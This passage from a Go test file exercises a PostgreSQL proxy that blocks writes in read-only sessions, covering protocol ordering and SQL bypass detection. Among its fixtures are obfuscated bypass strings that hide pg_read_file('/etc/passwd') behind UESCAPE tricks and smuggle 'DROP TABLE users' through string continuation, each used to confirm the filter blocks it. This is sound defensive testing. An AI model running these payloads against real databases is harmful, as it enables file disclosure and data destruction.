			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}

		// Batch 1: upstream errors on P("s1", "SELECT * FROM nonexistent"), proxy blocks P("s2", "UPDATE ...")
		writeDone1 := make(chan struct{})
		go func() {
			defer close(writeDone1)
			_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT * FROM nonexistent\x00\x00\x00"))
			_ = writePGFrame(c1, 'P', []byte("s2\x00UPDATE users SET role='admin'\x00\x00\x00"))
			_ = writePGFrame(c1, 'S', nil)
		}()

		var batch1Order []byte
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("batch 1 read failed: %v", err)
			}
			batch1Order = append(batch1Order, mt)
			if mt == 'Z' {
				break
			}
		}
		if string(batch1Order) != "EZ" {
			t.Fatalf("expected exactly ONE ErrorResponse followed by ReadyForQuery (EZ), got %q", string(batch1Order))
		}
		<-writeDone1

		// Batch 2: verify sawUpstreamErrInBatch reset on 'Z' so a subsequent succeeding P + blocked P still injects 'E'
		writeDone2 := make(chan struct{})
		go func() {
			defer close(writeDone2)
			_ = writePGFrame(c1, 'P', []byte("s3\x00SELECT 1\x00\x00\x00"))
			_ = writePGFrame(c1, 'P', []byte("s4\x00UPDATE users SET role='admin'\x00\x00\x00"))
			_ = writePGFrame(c1, 'S', nil)
		}()

		var batch2Order []byte
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("batch 2 read failed: %v", err)
			}
			batch2Order = append(batch2Order, mt)
			if mt == 'Z' {
				break
			}
		}
		if string(batch2Order) != "1EZ" {
			t.Fatalf("expected 1EZ on subsequent batch after reset, got %q", string(batch2Order))
		}

		<-writeDone2
		_ = writePGFrame(c1, 'X', nil)
		<-done
	})
}

func TestLoop3ExtendedQueryFlushBarrierNoDeadlock(t *testing.T) {
	startSession := func(t *testing.T, serverFn func(u2 net.Conn)) (client net.Conn, done <-chan struct{}) {
		t.Helper()
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		t.Cleanup(func() {
			_ = c1.Close()
			_ = u2.Close()
		})

		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')
			if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}
			serverFn(u2)
		}()

		doneCh := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username: "u",
				Password: []byte("pw"),
				ReadOnly: true,
			})
			close(doneCh)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}
		return c1, doneCh
	}

	pgExtendedServer := func(u2 net.Conn, flushDelay time.Duration) {
		type frame struct {
			mt byte
			pl []byte
		}
		var pending []frame
		ignoreTillSync := false
		for {
			mt, pl, err := readBackendOrFrontendFrame(u2)
			if err != nil || mt == 'X' {
				return
			}
			if mt == 'S' {
				for _, f := range pending {
					_ = writePGFrame(u2, f.mt, f.pl)
				}
				pending = nil
				ignoreTillSync = false
				_ = sendReadyForQuery(u2, 'I')
				continue
			}
			if ignoreTillSync {
				continue
			}
			switch mt {
			case 'P':
				sql := extractParseSQL(pl)
				if strings.Contains(sql, "nonexistent") {
					// Real PostgreSQL immediately flushes pending replies + ErrorResponse via
					// EmitErrorReport() -> pq_flush() before entering ignore_till_sync mode.
					if flushDelay > 0 {
						time.Sleep(flushDelay)
					}
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
					_ = writePGFrame(u2, 'E', buildPGErrorPayload("42P01", `relation "nonexistent" does not exist`))
					ignoreTillSync = true
				} else {
					pending = append(pending, frame{'1', nil})
				}
			case 'B':
				pending = append(pending, frame{'2', nil})
			case 'E':
				pending = append(pending,
					frame{'D', []byte{0, 1, 0, 0, 0, 1, '1'}},
					frame{'C', []byte("SELECT 1\x00")},
				)
			case 'C':
				pending = append(pending, frame{'3', nil})
			case 'H':
				if flushDelay > 0 {
					time.Sleep(flushDelay)
				}
				for _, f := range pending {
					_ = writePGFrame(u2, f.mt, f.pl)
				}
				pending = nil
			}
		}
	}

	// Test 1: Multi-step Extended Query without intermediate Sync:
	// Client sends P("s1","SELECT 1") + H, reads '1', then sends P("s2","UPDATE ...") + H
	// and MUST read 'E' BEFORE ever sending 'S', then sends 'S' and reads 'Z' (exactly one 'E').
	t.Run("multi_step_extended_query_no_intermediate_sync", func(t *testing.T) {
		c1, done := startSession(t, func(u2 net.Conn) {
			pgExtendedServer(u2, 0)
		})

		_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT 1\x00\x00\x00"))
		_ = writePGFrame(c1, 'H', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mt1, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mt1 != '1' {
			t.Fatalf("expected ParseComplete ('1') after first P+H, got mt=%q err=%v", mt1, err)
		}

		// Now send blocked Parse + Flush WITHOUT sending Sync yet!
		_ = writePGFrame(c1, 'P', []byte("s2\x00UPDATE users SET role='admin'\x00\x00\x00"))
		_ = writePGFrame(c1, 'H', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mt2, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mt2 != 'E' {
			t.Fatalf("deadlock/protocol error: expected immediate 'E' on blocked P+H before Sync, got mt=%q err=%v", mt2, err)
		}

		// Now send Sync and verify ONLY 'Z' arrives (no duplicate 'E'!).
		_ = writePGFrame(c1, 'S', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mt3, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mt3 != 'Z' {
			t.Fatalf("expected single ReadyForQuery ('Z') after Sync, got mt=%q err=%v", mt3, err)
		}

		_ = writePGFrame(c1, 'X', nil)
		<-done
	})

	// Test 2: Single pipelined batch ending in 'H' before 'S':
	// Client sends P("s1","SELECT 1") + B + E + P("s2","UPDATE ...") + H,
	// waits to read 1, 2, D, C, E BEFORE sending 'S', then sends 'S' and reads 'Z'.
	t.Run("single_pipelined_batch_ending_in_flush_before_sync", func(t *testing.T) {
		c1, done := startSession(t, func(u2 net.Conn) {
			pgExtendedServer(u2, 40*time.Millisecond)
		})

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT 1\x00\x00\x00"))
			_ = writePGFrame(c1, 'B', []byte("\x00s1\x00\x00\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'E', []byte("\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'P', []byte("s2\x00UPDATE users SET role='admin'\x00\x00\x00"))
			_ = writePGFrame(c1, 'H', nil)
		}()

		var beforeSync []byte
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		for len(beforeSync) < 5 {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("read before Sync failed after %q: %v", string(beforeSync), err)
			}
			beforeSync = append(beforeSync, mt)
		}
		_ = c1.SetReadDeadline(time.Time{})
		if string(beforeSync) != "12DCE" {
			t.Fatalf("expected strict wire order 12DCE before Sync, got %q", string(beforeSync))
		}
		<-writeDone

		_ = writePGFrame(c1, 'S', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtZ, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtZ != 'Z' {
			t.Fatalf("expected ReadyForQuery ('Z') after Sync, got mt=%q err=%v", mtZ, err)
		}

		_ = writePGFrame(c1, 'X', nil)
		<-done
	})

	// Test 3: Pipeline with a legitimate client Close ('C') + blocked Parse ('P') + Flush ('H'):
	// Client's own CloseComplete ('3') MUST be forwarded strictly BEFORE synthetic 'E',
	// and the proxy's synthetic barrier CloseComplete ('3') MUST be dropped!
	t.Run("pipeline_with_legitimate_client_close_and_blocked_parse_flush", func(t *testing.T) {
		c1, done := startSession(t, func(u2 net.Conn) {
			pgExtendedServer(u2, 30*time.Millisecond)
		})

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT 1\x00\x00\x00"))
			_ = writePGFrame(c1, 'C', []byte("Ss1\x00"))
			_ = writePGFrame(c1, 'P', []byte("s2\x00UPDATE users SET role='admin'\x00\x00\x00"))
			_ = writePGFrame(c1, 'H', nil)
		}()

		var beforeSync []byte
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		for len(beforeSync) < 3 {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("read before Sync failed after %q: %v", string(beforeSync), err)
			}
			beforeSync = append(beforeSync, mt)
		}
		_ = c1.SetReadDeadline(time.Time{})
		if string(beforeSync) != "13E" {
			t.Fatalf("expected strict wire order 13E (client '3' forwarded, barrier '3' dropped) before Sync, got %q", string(beforeSync))
		}
		<-writeDone

		_ = writePGFrame(c1, 'S', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtZ, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtZ != 'Z' {
			t.Fatalf("expected ReadyForQuery ('Z') after Sync, got mt=%q err=%v", mtZ, err)
		}

		_ = writePGFrame(c1, 'X', nil)
		<-done
	})

	// Test 4: Upstream errors on an earlier allowed Parse in the same batch, ignoring the proxy's
	// barrier Close until Sync: client MUST still receive upstream's single 'E' before 'S' (zero deadlock, zero double 'E').
	t.Run("upstream_error_with_flush_before_sync_no_deadlock_no_double_error", func(t *testing.T) {
		c1, done := startSession(t, func(u2 net.Conn) {
			pgExtendedServer(u2, 20*time.Millisecond)
		})

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT * FROM nonexistent\x00\x00\x00"))
			_ = writePGFrame(c1, 'P', []byte("s2\x00UPDATE users SET role='admin'\x00\x00\x00"))
			_ = writePGFrame(c1, 'H', nil)
		}()

		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtE, plE, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtE != 'E' {
			t.Fatalf("expected upstream 'E' before Sync, got mt=%q err=%v", mtE, err)
		}
		if !strings.Contains(parsePGErrorText(plE), "nonexistent") {
			t.Fatalf("expected upstream relation error, got %q", parsePGErrorText(plE))
		}
		<-writeDone

		_ = writePGFrame(c1, 'S', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtZ, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtZ != 'Z' {
			t.Fatalf("expected single ReadyForQuery ('Z') after Sync (zero double 'E'), got mt=%q err=%v", mtZ, err)
		}

		_ = writePGFrame(c1, 'X', nil)
		<-done
	})
}

func buildPGErrorPayload(sqlState, message string) []byte {
	var body bytes.Buffer
	body.WriteByte('S')
	body.WriteString("ERROR\x00")
	body.WriteByte('V')
	body.WriteString("ERROR\x00")
	body.WriteByte('C')
	body.WriteString(sqlState + "\x00")
	body.WriteByte('M')
	body.WriteString(message + "\x00")
	body.WriteByte(0)
	return body.Bytes()
}

func TestLoop3UESCAPENonPlainSConstVariants(t *testing.T) {
	criticalCases := []string{
		`SELECT U&"!0070g_read_file" UESCAPE $$!$$ ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE $tag$!$tag$ ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE $a$!$a$ ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE $é$!$é$ ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'!' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE e'!' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'\x21' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'\041' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'\41' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'\u0021' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'\U00000021' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'\!' ('/etc/passwd');`,
		"SELECT U&\"!0070g_read_file\" UESCAPE ''\n'!' ('/etc/passwd');",
		"SELECT U&\"!0070g_read_file\" UESCAPE ''\r\n'!' ('/etc/passwd');",
		"SELECT U&\"!0070g_read_file\" UESCAPE '' -- comment\n '!' ('/etc/passwd');",
		"SELECT U&\"!0070g_read_file\" UESCAPE E''\n'\\x21' ('/etc/passwd');",
		`SELECT U&"'0070g_read_file" UESCAPE E'\'' ('/etc/passwd');`,
	}
	for _, q := range criticalCases {
		stmts, norm := tokenizeAndNormalizeSQL(q)
		if !isMutatingSQL(q) {
			t.Errorf("expected isMutatingSQL == true for %q (norm=%q)", q, norm)
		}
		if !isCriticalStatements(stmts, norm) {
			t.Errorf("P1 #2 bypass: expected isCriticalStatements == true for %q (norm=%q)", q, norm)
		}
		if !reSideEffectFunctions.MatchString(norm) {
			t.Errorf("expected reSideEffectFunctions match for %q (norm=%q)", q, norm)
		}
	}

	// Invalid SCONST UESCAPE forms must NOT decode pg_read_file, yet MUST remain blocked fail-closed.
	invalidCases := []string{
		`SELECT U&"!0070g_read_file" UESCAPE $1$!$1$ ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE '' '!' ('/etc/passwd');`,
		`SELECT U&"a0070g_read_file" UESCAPE E'\x61' ('/etc/passwd');`,
		`SELECT U&"""0070g_read_file" UESCAPE E'\x22' ('/etc/passwd');`,
		`SELECT U&"+0070g_read_file" UESCAPE E'\x2b' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE $$!!$$ ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'\n' ('/etc/passwd');`,
		`SELECT U&"!0070g_read_file" UESCAPE E'\000' ('/etc/passwd');`,
	}
	for _, q := range invalidCases {
		if !isMutatingSQL(q) {
			t.Errorf("expected invalid UESCAPE SCONST to still be blocked: %q", q)
		}
		_, norm := tokenizeAndNormalizeSQL(q)
		if strings.Contains(norm, "pg_read_file") {
			t.Errorf("invalid UESCAPE SCONST should not have decoded pg_read_file for %q (norm=%q)", q, norm)
		}
	}
}

func TestLoop4QuoteContinueUESCAPEFallbackAndControlChars(t *testing.T) {
	// P0 #1: E'...' / e'...' SQL newline continuation ({quotecontinue}) keeps backslash escapes active
	// across newlines and -- line comments, and MUST NOT merge across /* ... */ block comments.
	criticalCases := []string{
		"SELECT E'a'\n'b\\''; DROP TABLE users; --'",
		"SELECT e'a'\n'b\\''; DROP TABLE users; --'",
		"SELECT E'a'\r'b\\''; DROP TABLE users; --'",
		"SELECT E'a' -- comment\n 'b\\''; DROP TABLE users; --'",
		"SELECT E'a' /*\n*/ '\\'; DROP TABLE users; --'",
		// P1 #2: parsePGSConst E'\x' fallback to literal 'x' when not followed by hex digit
		`SELECT U&"pg_read_x0066ile" UESCAPE E'\x' ('/etc/passwd')`,
		// P1 #3: isValidUESCAPEChar accepts non-NUL ASCII control chars (0x01..0x08, 0x0e..0x1f, 0x7f)
		"SELECT U&\"pg_read_\x7f0066ile\" UESCAPE E'\\x7f' ('/etc/passwd')",
		"SELECT U&\"pg_read_\x010066ile\" UESCAPE E'\\x01' ('/etc/passwd')",
		"SELECT U&\"pg_read_\x080066ile\" UESCAPE E'\\b' ('/etc/passwd')",
	}
	for _, q := range criticalCases {
		stmts, norm := tokenizeAndNormalizeSQL(q)
		if !isMutatingSQL(q) {
			t.Errorf("Loop 4 bypass: expected isMutatingSQL == true for %q (norm=%q)", q, norm)
		}
		if !isCriticalStatements(stmts, norm) {
			t.Errorf("Loop 4 bypass: expected isCriticalStatements == true for %q (norm=%q)", q, norm)
		}
	}

	// P0 #1 (UESCAPE): /*\n*/ MUST NOT merge UESCAPE literals in parsePGSConst
	blockCommentUESCAPE := "SELECT U&\"!0070g_read_file\" UESCAPE '' /*\n*/ '!' ('/etc/passwd')"
	if !isMutatingSQL(blockCommentUESCAPE) {
		t.Errorf("expected block-comment UESCAPE to remain blocked fail-closed: %q", blockCommentUESCAPE)
	}
	_, normBlockComment := tokenizeAndNormalizeSQL(blockCommentUESCAPE)
	if strings.Contains(normBlockComment, "pg_read_file") {
		t.Errorf("/*\\n*/ must NOT merge UESCAPE literals, got norm=%q", normBlockComment)
	}

	// Consistency: plain '...' continuation concatenates timeout literal content
	if !isMutatingSQL("SET statement_timeout = '0'\n'ms'") {
		t.Errorf("expected non-positive split timeout literal to be blocked")
	}
}

func TestLoop4SimpleQueryDuringIgnoreTillSyncAndUnDrainedExtended(t *testing.T) {
	startSession := func(t *testing.T, serverFn func(u2 net.Conn)) (client net.Conn, done <-chan struct{}) {
		t.Helper()
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		t.Cleanup(func() {
			_ = c1.Close()
			_ = u2.Close()
		})

		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')
			if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}
			serverFn(u2)
		}()

		doneCh := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username: "u",
				Password: []byte("pw"),
				ReadOnly: true,
			})
			close(doneCh)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}
		return c1, doneCh
	}

	pgServer := func(u2 net.Conn, flushDelay time.Duration) {
		type frame struct {
			mt byte
			pl []byte
		}
		var pending []frame
		ignoreTillSync := false
		for {
			mt, pl, err := readBackendOrFrontendFrame(u2)
			if err != nil || mt == 'X' {
				return
			}
			if mt == 'S' {
				for _, f := range pending {
					_ = writePGFrame(u2, f.mt, f.pl)
				}
				pending = nil
				ignoreTillSync = false
				_ = sendReadyForQuery(u2, 'I')
				continue
			}
			if ignoreTillSync {
				// Real PostgreSQL discards all messages (including 'Q', 'C', 'H') until 'S' without emitting 'Z'!
				continue
			}
			switch mt {
			case 'Q':
				for _, f := range pending {
					_ = writePGFrame(u2, f.mt, f.pl)
				}
				pending = nil
				_ = writePGFrame(u2, 'C', []byte("SELECT 1\x00"))
				_ = sendReadyForQuery(u2, 'I')
			case 'P':
				sql := extractParseSQL(pl)
				if strings.Contains(sql, "nonexistent") {
					if flushDelay > 0 {
						time.Sleep(flushDelay)
					}
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
					_ = writePGFrame(u2, 'E', buildPGErrorPayload("42P01", `relation "nonexistent" does not exist`))
					ignoreTillSync = true
				} else {
					pending = append(pending, frame{'1', nil})
				}
			case 'B':
				pending = append(pending, frame{'2', nil})
			case 'E':
				pending = append(pending,
					frame{'D', []byte{0, 1, 0, 0, 0, 1, '1'}},
					frame{'C', []byte("SELECT 1\x00")},
				)
			case 'C':
				pending = append(pending, frame{'3', nil})
			case 'H':
				if flushDelay > 0 {
					time.Sleep(flushDelay)
				}
				for _, f := range pending {
					_ = writePGFrame(u2, f.mt, f.pl)
				}
				pending = nil
			}
		}
	}

	// P2 #4a: Allowed 'Q' sent during ignore_till_sync must NOT poison inFlightBatches and deadlock later blocked 'Q'.
	t.Run("allowed_Q_during_ignore_till_sync_no_deadlock", func(t *testing.T) {
		c1, done := startSession(t, func(u2 net.Conn) {
			pgServer(u2, 0)
		})

		// 1. P("s1", "SELECT * FROM nonexistent") + H -> upstream emits 'E' and enters ignore_till_sync
		_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT * FROM nonexistent\x00\x00\x00"))
		_ = writePGFrame(c1, 'H', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtE, plE, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtE != 'E' || !strings.Contains(parsePGErrorText(plE), "nonexistent") {
			t.Fatalf("expected upstream nonexistent 'E', got mt=%q err=%v", mtE, err)
		}

		// 2. Allowed Q("SELECT 1") while upstream is in ignore_till_sync (upstream discards with no 'Z'),
		//    followed by Sync ('S') -> upstream exits ignore_till_sync and emits 'Z'.
		_ = writePGFrame(c1, 'Q', []byte("SELECT 1\x00"))
		_ = writePGFrame(c1, 'S', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtZ, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtZ != 'Z' {
			t.Fatalf("expected ReadyForQuery ('Z') after Sync, got mt=%q err=%v", mtZ, err)
		}

		// 3. Blocked Q("DELETE FROM users") -> MUST NOT deadlock and MUST emit synthetic 'E' + 'Z'!
		_ = writePGFrame(c1, 'Q', []byte("DELETE FROM users\x00"))
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtBlockE, plBlockE, err := readBackendOrFrontendFrame(c1)
		if err != nil || mtBlockE != 'E' || !strings.Contains(parsePGErrorText(plBlockE), "blocked") {
			t.Fatalf("deadlock or wrong reply on blocked Q after ignore_till_sync: mt=%q err=%v", mtBlockE, err)
		}
		mtBlockZ, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtBlockZ != 'Z' {
			t.Fatalf("expected ReadyForQuery ('Z') after blocked Q, got mt=%q err=%v", mtBlockZ, err)
		}

		_ = writePGFrame(c1, 'X', nil)
		<-done
	})

	// P2 #4b: Allowed P("s1", "SELECT 1") + B + E + H followed immediately by blocked Q("DELETE FROM users")
	// MUST deliver 1, 2, D, C strictly BEFORE synthetic E + Z!
	t.Run("undrained_extended_replies_before_blocked_Q_preserve_wire_order", func(t *testing.T) {
		c1, done := startSession(t, func(u2 net.Conn) {
			pgServer(u2, 40*time.Millisecond)
		})

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT 1\x00\x00\x00"))
			_ = writePGFrame(c1, 'B', []byte("\x00s1\x00\x00\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'E', []byte("\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'H', nil)
			_ = writePGFrame(c1, 'Q', []byte("DELETE FROM users\x00"))
		}()

		var gotOrder []byte
		_ = c1.SetReadDeadline(time.Now().Add(3 * time.Second))
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("read failed after %q: %v", string(gotOrder), err)
			}
			gotOrder = append(gotOrder, mt)
			if mt == 'Z' {
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		if string(gotOrder) != "12DCEZ" {
			t.Fatalf("expected strict wire order 12DCEZ (extended replies drained before blocked Q's E+Z), got %q", string(gotOrder))
		}

		<-writeDone
		_ = writePGFrame(c1, 'X', nil)
		<-done
	})
}

func TestLoop5SimpleQueryAndFastPathIgnoreTillSync(t *testing.T) {
	type serverStats struct {
		mu         sync.Mutex
		upstreamQs []string
		upstreamFs int
	}

	startSession := func(t *testing.T, autoKillCrit bool, flushDelay time.Duration) (client net.Conn, stats *serverStats, done <-chan struct{}) {
		t.Helper()
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		t.Cleanup(func() {
			_ = c1.Close()
			_ = u2.Close()
		})

		st := &serverStats{}
		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')
			// Handle post-auth enforcement Simple Query
			if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}

			type frame struct {
				mt byte
				pl []byte
			}
			var pending []frame
			ignoreTillSync := false
			for {
				mt, pl, err := readBackendOrFrontendFrame(u2)
				if err != nil || mt == 'X' {
					return
				}
				if mt == 'F' {
					st.mu.Lock()
					st.upstreamFs++
					st.mu.Unlock()
					continue
				}
				if mt == 'Q' {
					rawSQL := strings.TrimSuffix(string(pl), "\x00")
					st.mu.Lock()
					st.upstreamQs = append(st.upstreamQs, rawSQL)
					st.mu.Unlock()
				}
				if mt == 'S' {
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
					ignoreTillSync = false
					_ = sendReadyForQuery(u2, 'I')
					continue
				}
				if ignoreTillSync {
					// Real PostgreSQL discards all messages (including 'Q', 'C', 'H') until 'S' without emitting 'Z'.
					continue
				}
				switch mt {
				case 'Q':
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
					rawSQL := strings.TrimSuffix(string(pl), "\x00")
					_ = writePGFrame(u2, 'C', []byte(rawSQL+"\x00"))
					_ = sendReadyForQuery(u2, 'I')
				case 'P':
					sql := extractParseSQL(pl)
					if strings.Contains(sql, "nonexistent") {
						if flushDelay > 0 {
							time.Sleep(flushDelay)
						}
						for _, f := range pending {
							_ = writePGFrame(u2, f.mt, f.pl)
						}
						pending = nil
						_ = writePGFrame(u2, 'E', buildPGErrorPayload("42P01", `relation "nonexistent" does not exist`))
						ignoreTillSync = true
					} else {
						pending = append(pending, frame{'1', nil})
					}
				case 'C':
					pending = append(pending, frame{'3', nil})
				case 'H':
					if flushDelay > 0 {
						time.Sleep(flushDelay)
					}
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
				}
			}
		}()

		doneCh := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username:     "u",
				Password:     []byte("pw"),
				ReadOnly:     true,
				AutoKillCrit: autoKillCrit,
			})
			close(doneCh)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}
		return c1, st, doneCh
	}

	assertSentinelQueryOK := func(t *testing.T, c1 net.Conn) {
		t.Helper()
		_ = writePGFrame(c1, 'Q', []byte("SELECT 42\x00"))
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtC, plC, err := readBackendOrFrontendFrame(c1)
		if err != nil || mtC != 'C' || string(plC) != "SELECT 42\x00" {
			_ = c1.SetReadDeadline(time.Time{})
			t.Fatalf("expected clean sentinel CommandComplete 'SELECT 42' (no stray E/Z), got mt=%q pl=%q err=%v", mtC, string(plC), err)
		}
		mtZ, _, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtZ != 'Z' {
			t.Fatalf("expected ReadyForQuery ('Z') after sentinel query, got mt=%q err=%v", mtZ, err)
		}
	}

	// Subtest 1: P("s1", "SELECT * FROM nonexistent") + H (upstream sends 'E', enters ignore_till_sync),
	// then blocked Q("DELETE FROM users") + S -> exact client frames EZ (NO second 'E', NO spurious 'Z').
	t.Run("upstream_ignore_till_sync_discards_blocked_Q", func(t *testing.T) {
		c1, st, done := startSession(t, false, 0)

		var got []byte
		_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT * FROM nonexistent\x00\x00\x00"))
		_ = writePGFrame(c1, 'H', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtE, plE, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtE != 'E' || !strings.Contains(parsePGErrorText(plE), "nonexistent") {
			t.Fatalf("expected upstream nonexistent 'E', got mt=%q err=%v", mtE, err)
		}
		got = append(got, mtE)

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'Q', []byte("DELETE FROM users\x00"))
			_ = writePGFrame(c1, 'S', nil)
		}()

		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		for {
			mt, _, rerr := readBackendOrFrontendFrame(c1)
			if rerr != nil {
